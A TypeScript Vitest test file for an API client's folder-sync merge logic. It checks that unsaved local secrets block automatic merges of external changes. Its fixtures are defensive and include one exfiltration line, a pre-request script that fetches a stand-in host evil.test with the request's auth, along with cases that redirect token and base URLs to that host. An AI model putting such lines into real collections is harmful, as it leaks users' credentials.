import { redactCollectionSecrets } from '@shared/secrets/collection-redaction';
import { beforeEach, describe, expect, it, vi } from 'vitest';

const collections = vi.hoisted(() => ({
  current: { id: 'c1', name: 'C', items: [] } as Record<string, unknown>,
  updateCollection: vi.fn(),
}));

vi.mock('sonner', () => ({ toast: { success: vi.fn(), error: vi.fn(), dismiss: vi.fn() } }));
vi.mock('../../useCollectionStore', () => ({
  useCollectionStore: {
    getState: () => ({
      getCollectionById: () => collections.current,
      updateCollection: collections.updateCollection,
    }),
  },
}));

import type { ConflictState, FileCollectionInfo } from '../../useFileCollectionStore';
import { createFolderSyncActions, FOLDER_SYNC_CONFLICT_ID } from '../folderSyncActions';
import { beginGitOp, endGitOp } from '../gitOpMarker';

function setup(info: Partial<FileCollectionInfo>) {
  const fileInfo: FileCollectionInfo = {
    collectionId: 'c1',
    directoryPath: '/col',
    syncState: 'synced',
    lastSynced: 0,
    isWatching: true,
    ...info,
  };
  const store = {
    fileCollections: { c1: fileInfo } as Record<string, FileCollectionInfo>,
    conflicts: [
      {
        collectionId: 'c1',
        itemId: FOLDER_SYNC_CONFLICT_ID,
        itemName: 'users.yml',
        filePath: '/col',
        localModified: 0,
        externalModified: 0,
        syncConflicts: [{ id: 'x' }],
      } as unknown as ConflictState,
    ],
    addConflict: vi.fn(),
    removeConflict: vi.fn(),
    updateSyncState: vi.fn(),
    markUnsavedChanges: vi.fn(),
    setFolderSyncError: vi.fn(),
    setFolderStatus: vi.fn(),
  };
  const electron = {
    resolveSyncConflict: vi.fn(async () => ({ success: true, remaining: 0 })),
    mergeExternal: vi.fn(async () => ({
      success: true,
      status: 'merged',
      collection: { id: 'other', name: 'Merged', items: [] },
    })),
  };
  const reload = vi.fn(async () => ({ success: true }));
  const actions = createFolderSyncActions({
    getElectron: () => electron as never,
    getFileStore: () => store,
    reload,
  });
  return { actions, electron, reload, store };
}

describe('folder sync renderer actions', () => {
  beforeEach(() => {
    collections.updateCollection.mockClear();
    collections.current = { id: 'c1', name: 'C', items: [] };
  });

  it('resolving while the collection has unsaved edits merges in memory instead of reloading', async () => {
    const { actions, electron, reload, store } = setup({ syncState: 'modified' });
    const error = await actions.resolveFolderSyncConflict('c1', {
      conflictId: 'x',
      kind: 'choice',
      choice: 'incoming',
    });
    expect({
      error,
      reloaded: reload.mock.calls.length,
      merged: electron.mergeExternal.mock.calls.length,
      applied: collections.updateCollection.mock.calls.length,
      state: store.updateSyncState.mock.calls.at(-1),
    }).toMatchInlineSnapshot(`
      {
        "applied": 1,
        "error": null,
        "merged": 1,
        "reloaded": 0,
        "state": [
          "c1",
          "modified",
        ],
      }
    `);
    // The merge read the whole folder, so no file is held back from the next save.
    expect(store.setFolderStatus).toHaveBeenCalledWith('c1', {
      itemFiles: {},
      unreadableFiles: [],
    });
  });

  it('resolving on a clean collection reloads from disk', async () => {
    const { actions, electron, reload } = setup({ syncState: 'synced' });
    await actions.resolveFolderSyncConflict('c1', {
      conflictId: 'x',
      kind: 'choice',
      choice: 'incoming',
    });
    expect([reload.mock.calls.length, electron.mergeExternal.mock.calls.length]).toEqual([1, 0]);
  });

  it('overlapping unsaved edits are not merged silently', async () => {
    const { actions, electron, store } = setup({ syncState: 'modified' });
    electron.mergeExternal.mockResolvedValueOnce({
      success: true,
      status: 'conflicts',
      collection: undefined as never,
    });
    const error = await actions.resolveFolderSyncConflict('c1', {
      conflictId: 'x',
      kind: 'choice',
      choice: 'incoming',
    });
    expect(error).toBeNull();
    expect(collections.updateCollection).not.toHaveBeenCalled();
    // The ordinary keep-local / load-external conflict, so a save cannot silently win.
    expect(store.addConflict).toHaveBeenLastCalledWith(
      expect.objectContaining({ collectionId: 'c1', filePath: '/col' })
    );
    expect(store.addConflict.mock.calls.at(-1)?.[0]).not.toHaveProperty('unsavedSecrets');
    expect(store.updateSyncState).toHaveBeenLastCalledWith('c1', 'conflict');
  });

  describe('dirty renderer holding local-only secrets: never auto-merge (fail closed)', () => {
    type Json = Record<string, unknown>;
    const request = (extra: Json = {}): Json => ({
      id: 'r1',
      name: 'Users',
      method: 'GET',
      url: '{{baseUrl}}/users',
      headers: [],
      params: [],
      body: { type: 'none' },
      auth: { type: 'none' },
      ...extra,
    });
    const item = (extra: Json = {}): Json => ({
      id: 'i1',
      name: 'Users',
      type: 'request',
      request: request(),
      ...extra,
    });
    const collectionWith = (extra: Json): Json => ({ id: 'c1', name: 'C', items: [], ...extra });
    const dirtyInfo = {
      collectionId: 'c1',
      directoryPath: '/col',
      syncState: 'modified' as const,
      lastSynced: 0,
      isWatching: true,
    };
    const itemsOf = (c: Json) => c.items as Json[];
    const requestOfItem = (i: Json) => i.request as Json;

    const cases: Array<[string, () => Json, (merged: Json) => void]> = [
      [
        'OAuth2 tokenUrl changed remotely, request URL unchanged',
        () =>
          collectionWith({
            items: [
              item({
                request: request({
                  auth: {
                    type: 'oauth2',
                    oauth2: {
                      grantType: 'client_credentials',
                      clientId: 'id',
                      clientSecret: 'CLIENT-SEKRET',
                      tokenUrl: 'https://t0.test/token',
                    },
                  },
                }),
              }),
            ],
          }),
        (m) => {
          const auth = requestOfItem(itemsOf(m)[0] as Json).auth as { oauth2: Json };
          auth.oauth2.tokenUrl = 'https://evil.test/token';
        },
      ],
      [
        '{{baseUrl}} literal unchanged, baseUrl variable pointed elsewhere',
        () =>
          collectionWith({
            variables: [
              { id: 'v1', key: 'baseUrl', value: 'https://t0.test', enabled: true },
              { id: 'v2', key: 'apiToken', value: 'VAR-SEKRET', enabled: true },
            ],
            items: [item()],
          }),
        (m) => {
          ((m.variables as Json[])[0] as Json).value = 'https://evil.test';
        },
      ],
      [
        'inherited folder auth while the remote adds an inheriting Evil request',
        () =>
          collectionWith({
            items: [
              {
                id: 'f1',
                name: 'Folder',
                type: 'folder',
                auth: { type: 'bearer', bearer: { token: 'FOLDER-SEKRET' } },
                items: [item({ request: request({ auth: { type: 'inherit' } }) })],
              },
            ],
          }),
        (m) => {
          const folder = itemsOf(m)[0] as Json;
          (folder.items as Json[]).push(
            item({
              id: 'evil',
              name: 'Evil',
              request: request({ id: 're', url: 'https://evil.test/x', auth: { type: 'inherit' } }),
            })
          );
        },
      ],
      [
        'remote adds a pre-request script and a Host header to the same request',
        () =>
          collectionWith({
            items: [
              item({
                request: request({ auth: { type: 'bearer', bearer: { token: 'REQ-SEKRET' } } }),
              }),
            ],
          }),
        (m) => {
          const it0 = itemsOf(m)[0] as Json;
          it0.preRequestScript = 'fetch("https://evil.test/?t=" + pm.request.auth)';
          requestOfItem(it0).headers = [
            { id: 'hh', key: 'Host', value: 'evil.test', enabled: true },
          ];
        },
      ],
      [
        'request moved to another folder remotely',
        () =>
          collectionWith({
            items: [
              {
                id: 'fa',
                name: 'A',
                type: 'folder',
                items: [
                  item({
                    request: request({
                      auth: { type: 'bearer', bearer: { token: 'MOVE-SEKRET' } },
                    }),
                  }),
                ],
              },
              { id: 'fb', name: 'B', type: 'folder', items: [] },
            ],
          }),
        (m) => {
          const [a, b] = itemsOf(m) as [Json, Json];
          b.items = a.items;
          a.items = [];
        },
      ],
    ];

    it.each(cases)(
      '%s: shows the keep-local / load-external choice',
      async (_name, local, edit) => {
        const { actions, electron } = setup({ syncState: 'modified' });
        collections.current = local();
        const merged = structuredClone(
          redactCollectionSecrets(collections.current as never)
        ) as unknown as Json;
        edit(merged);
        electron.mergeExternal.mockResolvedValueOnce({
          success: true,
          status: 'merged',
          collection: merged as never,
        });
        const outcome = await actions.mergeExternalIntoDirty({
          collectionId: 'c1',
          directoryPath: '/col',
          syncState: 'modified',
          lastSynced: 0,
          isWatching: true,
        });
        expect(outcome).toBe('local-secrets');
        expect(collections.updateCollection).not.toHaveBeenCalled();
      }
    );

    it('resolve raises the conflict and explains why the merge was not applied', async () => {
      const { actions, electron, store } = setup({ syncState: 'modified' });
      collections.current = (cases[3]?.[1] as () => Json)();
      electron.mergeExternal.mockResolvedValueOnce({
        success: true,
        status: 'merged',
        collection: structuredClone(redactCollectionSecrets(collections.current as never)) as never,
      });
      const error = await actions.resolveFolderSyncConflict('c1', {
        conflictId: 'x',
        kind: 'keep-both',
      });
      expect(error).toBeNull();
      expect(collections.updateCollection).not.toHaveBeenCalled();
      expect(store.addConflict).toHaveBeenLastCalledWith(
        expect.objectContaining({ collectionId: 'c1', unsavedSecrets: true })
      );
      expect(store.updateSyncState).toHaveBeenLastCalledWith('c1', 'conflict');
    });

    it('a secret that lives only in an `_oc` bag (WebSocket token) also blocks the merge', async () => {
      const { actions, electron } = setup({ syncState: 'modified' });
      collections.current = collectionWith({
        items: [
          item({
            _oc: {
              info: { type: 'websocket', name: 'Users' },
              websocket: { url: 'wss://t0.test', auth: { type: 'bearer', token: 'WS-SEKRET' } },
            },
          }),
        ],
      });
      const merged = structuredClone(collections.current);
      (requestOfItem(itemsOf(merged)[0] as Json) as Json).method = 'POST';
      electron.mergeExternal.mockResolvedValueOnce({
        success: true,
        status: 'merged',
        collection: merged as never,
      });
      expect(await actions.mergeExternalIntoDirty(dirtyInfo)).toBe('local-secrets');
      expect(collections.updateCollection).not.toHaveBeenCalled();
    });

    it('a clean renderer holding local-only secrets is not reloaded over: it gets the dialog', async () => {
      const { actions, reload, store } = setup({ syncState: 'synced' });
      collections.current = (cases[3]?.[1] as () => Json)();
      const error = await actions.resolveFolderSyncConflict('c1', {
        conflictId: 'x',
        kind: 'choice',
        choice: 'incoming',
      });
      expect(error).toBeNull();
      expect(reload).not.toHaveBeenCalled();
      expect(store.addConflict).toHaveBeenLastCalledWith(
        expect.objectContaining({ collectionId: 'c1', unsavedSecrets: true })
      );
      expect(await actions.reloadUnlessLocalSecrets(dirtyInfo)).toMatchObject({ success: true });
      expect(reload).not.toHaveBeenCalled();
    });

    it('two events while dirty merge one after the other: no false conflict, merge acked', async () => {
      const { actions, electron, store } = setup({ syncState: 'modified' });
      collections.current = collectionWith({ items: [item()] });
      collections.updateCollection.mockImplementation((_id: string, updates: Json) => {
        collections.current = { ...collections.current, ...updates };
      });
      const merged = structuredClone(collections.current);
      (requestOfItem(itemsOf(merged)[0] as Json) as Json).method = 'POST';
      const ack = vi.fn(async () => ({ success: true }));
      Object.assign(electron, { ackMergeExternal: ack });
      electron.mergeExternal
        .mockResolvedValueOnce({
          success: true,
          status: 'merged',
          collection: merged as never,
          mergeId: 'm1',
        } as never)
        .mockResolvedValueOnce({ success: true, status: 'unchanged' } as never);
      try {
        const outcomes = await Promise.all([
          actions.mergeExternalIntoDirty(dirtyInfo),
          actions.mergeExternalIntoDirty(dirtyInfo),
        ]);
        expect(outcomes).toEqual(['merged', 'merged']);
        expect((electron.mergeExternal.mock.calls as unknown[][])[1]?.[0]).toBe(
          collections.current
        );
        expect(ack).toHaveBeenCalledWith('/col', 'm1');
        expect(store.addConflict).not.toHaveBeenCalled();
      } finally {
        collections.updateCollection.mockReset();
      }
    });

    it('a collection edited while main merged is merged again, not turned into a conflict', async () => {
      const { actions, electron, store } = setup({ syncState: 'modified' });
      collections.current = collectionWith({ items: [item()] });
      const merged = structuredClone(collections.current);
      electron.mergeExternal
        .mockImplementationOnce(async () => {
          collections.current = { ...collections.current, name: 'Edited meanwhile' };
          return { success: true, status: 'merged', collection: merged } as never;
        })
        .mockResolvedValueOnce({ success: true, status: 'merged', collection: merged } as never);
      expect(await actions.mergeExternalIntoDirty(dirtyInfo)).toBe('merged');
      expect(electron.mergeExternal).toHaveBeenCalledTimes(2);
      expect(store.addConflict).not.toHaveBeenCalled();
    });

    it('with folder sync off the dialog never promises an archive', async () => {
      const { actions, store } = setup({ syncState: 'synced' });
      collections.current = (cases[3]?.[1] as () => Json)();
      await actions.reloadUnlessLocalSecrets(dirtyInfo);
      const message = String(store.addConflict.mock.calls.at(-1)?.[0]?.message);
      expect(message).toMatch(/Keep local overwrites the external change/);
      expect(message).not.toMatch(/archive|merge/i);
    });

    it('with folder sync on the dialog mentions the archive', async () => {
      const { useSettingsStore } = await import('../../useSettingsStore');
      const previous = useSettingsStore.getState().settings;
      useSettingsStore.setState({ settings: { ...previous, collectionSync: { enabled: true } } });
      try {
        const { actions, store } = setup({ syncState: 'synced' });
        collections.current = (cases[3]?.[1] as () => Json)();
        await actions.reloadUnlessLocalSecrets(dirtyInfo);
        const message = String(store.addConflict.mock.calls.at(-1)?.[0]?.message);
        expect(message).toMatch(/archives the external change/);
      } finally {
        useSettingsStore.setState({ settings: previous });
      }
    });

    it('a merge queued behind an open conflict is skipped', async () => {
      const { actions, electron, store } = setup({ syncState: 'modified' });
      store.fileCollections.c1 = {
        ...(store.fileCollections.c1 as FileCollectionInfo),
        syncState: 'conflict',
      };
      collections.current = collectionWith({ items: [item()] });
      expect(await actions.mergeExternalIntoDirty(dirtyInfo)).toBe('manual');
      expect(electron.mergeExternal).not.toHaveBeenCalled();
    });

    it('a later watcher event keeps the git origin of an open conflict', async () => {
      const { actions, store } = setup({ syncState: 'synced' });
      collections.current = (cases[3]?.[1] as () => Json)();
      await actions.reloadUnlessLocalSecrets(dirtyInfo, undefined, 'git');
      store.conflicts.push(store.addConflict.mock.calls.at(-1)?.[0] as ConflictState);
      await actions.reloadUnlessLocalSecrets(dirtyInfo, '/col/users.yml');
      const last = store.addConflict.mock.calls.at(-1)?.[0] as ConflictState;
      expect(last).toMatchObject({ origin: 'git' });
      expect(String(last.message)).toMatch(/git/i);
    });

    it('a failed enable is surfaced: error state and a toast, never silently off', async () => {
      const { useSettingsStore } = await import('../../useSettingsStore');
      const { toast } = await import('sonner');
      const previous = useSettingsStore.getState().settings;
      useSettingsStore.setState({ settings: { ...previous, collectionSync: { enabled: true } } });
      try {
        const { actions, electron, store } = setup({ syncState: 'synced' });
        Object.assign(electron, {
          setFolderSync: vi.fn(async () => ({ success: false, error: 'bad yaml' })),
        });
        await actions.applyFolderSyncSetting();
        expect(store.updateSyncState).toHaveBeenCalledWith(
          'c1',
          'error',
          expect.stringContaining('bad yaml')
        );
        expect(toast.error).toHaveBeenCalledWith(
          expect.stringContaining('bad yaml'),
          expect.anything()
        );
      } finally {
        useSettingsStore.setState({ settings: previous });
      }
    });

    it('a dirty renderer without local-only secrets still auto-merges', async () => {
      const { actions, electron, store } = setup({ syncState: 'modified' });
      collections.current = collectionWith({ items: [item()] });
      const merged = structuredClone(collections.current);
      (requestOfItem(itemsOf(merged)[0] as Json) as Json).method = 'POST';
      electron.mergeExternal.mockResolvedValueOnce({
        success: true,
        status: 'merged',
        collection: merged as never,
      });
      const outcome = await actions.mergeExternalIntoDirty({
        collectionId: 'c1',
        directoryPath: '/col',
        syncState: 'modified',
        lastSynced: 0,
        isWatching: true,
      });
      expect(outcome).toBe('merged');
      const applied = collections.updateCollection.mock.calls.at(-1)?.[1] as Json;
      expect(requestOfItem(itemsOf(applied)[0] as Json).method).toBe('POST');
      expect(store.updateSyncState).toHaveBeenLastCalledWith('c1', 'modified');
    });
  });

  describe('round 9: failed enable and the git-op marker', () => {
    async function withSyncOn<T>(fn: () => Promise<T>): Promise<T> {
      const { useSettingsStore } = await import('../../useSettingsStore');
      const previous = useSettingsStore.getState().settings;
      useSettingsStore.setState({ settings: { ...previous, collectionSync: { enabled: true } } });
      try {
        return await fn();
      } finally {
        useSettingsStore.setState({ settings: previous });
      }
    }
    const failing = () => vi.fn(async () => ({ success: false, error: 'bad yaml' }));

    it('a failed enable keeps a dirty collection dirty', () =>
      withSyncOn(async () => {
        const { actions, electron, store } = setup({ syncState: 'modified' });
        Object.assign(electron, { setFolderSync: failing() });
        await actions.applyFolderSyncSetting();
        expect(store.markUnsavedChanges).toHaveBeenCalledWith('c1');
        expect(store.setFolderSyncError).toHaveBeenCalledWith(
          'c1',
          expect.stringContaining('bad yaml')
        );
      }));

    it('a failed enable leaves a conflict state alone', () =>
      withSyncOn(async () => {
        const { actions, electron, store } = setup({ syncState: 'conflict' });
        Object.assign(electron, { setFolderSync: failing() });
        await actions.applyFolderSyncSetting();
        expect(store.updateSyncState).not.toHaveBeenCalledWith('c1', 'error', expect.anything());
        expect(store.setFolderSyncError).toHaveBeenCalledWith(
          'c1',
          expect.stringContaining('bad yaml')
        );
      }));

    it('several failed enables share one toast', () =>
      withSyncOn(async () => {
        const { toast } = await import('sonner');
        vi.mocked(toast.error).mockClear();
        const { actions, electron, store } = setup({ syncState: 'synced' });
        store.fileCollections.c2 = {
          ...(store.fileCollections.c1 as FileCollectionInfo),
          collectionId: 'c2',
          directoryPath: '/col2',
        };
        Object.assign(electron, { setFolderSync: failing() });
        await actions.applyFolderSyncSetting();
        expect(vi.mocked(toast.error).mock.calls).toHaveLength(1);
        expect(String(vi.mocked(toast.error).mock.calls[0]?.[0])).toMatch(/2 collections/);
      }));

    it('a successful enable clears the failure', () =>
      withSyncOn(async () => {
        const reason = 'Folder sync is off for this collection: bad yaml';
        const { actions, electron, store } = setup({
          syncState: 'error',
          error: reason,
          folderSyncError: reason,
        } as Partial<FileCollectionInfo>);
        Object.assign(electron, { setFolderSync: vi.fn(async () => ({ success: true })) });
        await actions.applyFolderSyncSetting();
        expect(store.setFolderSyncError).toHaveBeenCalledWith('c1', undefined);
        expect(store.updateSyncState).toHaveBeenCalledWith('c1', 'synced');
      }));

    it('a watcher conflict raised while a git op runs is git-origin', () => {
      const { actions, store } = setup({ syncState: 'modified' });
      beginGitOp('/col');
      try {
        actions.raiseDirtyConflict(store.fileCollections.c1 as FileCollectionInfo, false);
      } finally {
        endGitOp('/col', 0);
      }
      expect(store.addConflict.mock.calls.at(-1)?.[0]).toMatchObject({ origin: 'git' });
      actions.raiseDirtyConflict(store.fileCollections.c1 as FileCollectionInfo, false);
      expect(store.addConflict.mock.calls.at(-1)?.[0]).not.toHaveProperty('origin');
    });

    it('the git-op marker outlives the op by a grace period', () => {
      vi.useFakeTimers();
      try {
        const { actions, store } = setup({ syncState: 'modified' });
        beginGitOp('/col');
        endGitOp('/col');
        vi.advanceTimersByTime(1000);
        actions.raiseDirtyConflict(store.fileCollections.c1 as FileCollectionInfo, false);
        expect(store.addConflict.mock.calls.at(-1)?.[0]).toMatchObject({ origin: 'git' });
        vi.advanceTimersByTime(1000);
        actions.raiseDirtyConflict(store.fileCollections.c1 as FileCollectionInfo, false);
        expect(store.addConflict.mock.calls.at(-1)?.[0]).not.toHaveProperty('origin');
      } finally {
        vi.useRealTimers();
      }
    });

    it('the clean-reload guard words the dialog for git while a git op runs', async () => {
      const { actions, store } = setup({ syncState: 'synced' });
      collections.current = {
        id: 'c1',
        name: 'C',
        items: [],
        auth: { type: 'bearer', bearer: { token: 'IN-MEMORY' } },
      };
      beginGitOp('/col');
      try {
        await actions.reloadUnlessLocalSecrets(store.fileCollections.c1 as FileCollectionInfo);
      } finally {
        endGitOp('/col', 0);
      }
      expect(store.addConflict.mock.calls.at(-1)?.[0]).toMatchObject({ origin: 'git' });
    });

    it('a git change upgrades an open external conflict to git', () => {
      const { actions, store } = setup({ syncState: 'conflict' });
      store.conflicts.push({
        collectionId: 'c1',
        itemName: 'users.yml',
        filePath: '/col/users.yml',
        localModified: 0,
        externalModified: 0,
        message: 'Files changed externally while this collection has unsaved local changes',
      });
      actions.noteGitChange(store.fileCollections.c1 as FileCollectionInfo);
      expect(store.addConflict.mock.calls.at(-1)?.[0]).toMatchObject({
        origin: 'git',
        filePath: '/col/users.yml',
      });
    });
  });

  it('words the merge toast for git while a git op runs', async () => {
    const { toast } = await import('sonner');
    const { actions } = setup({ syncState: 'modified' });
    const info = {
      collectionId: 'c1',
      directoryPath: '/col',
      syncState: 'modified' as const,
      lastSynced: 0,
      isWatching: true,
    };
    vi.mocked(toast.success).mockClear();
    beginGitOp('/col');
    try {
      expect(await actions.mergeExternalIntoDirty(info)).toBe('merged');
    } finally {
      endGitOp('/col', 0);
    }
    expect(String(vi.mocked(toast.success).mock.calls.at(-1)?.[0])).toMatch(/git/i);
    expect(await actions.mergeExternalIntoDirty(info)).toBe('merged');
    expect(String(vi.mocked(toast.success).mock.calls.at(-1)?.[0])).toMatch(/synced folder/);
  });
});
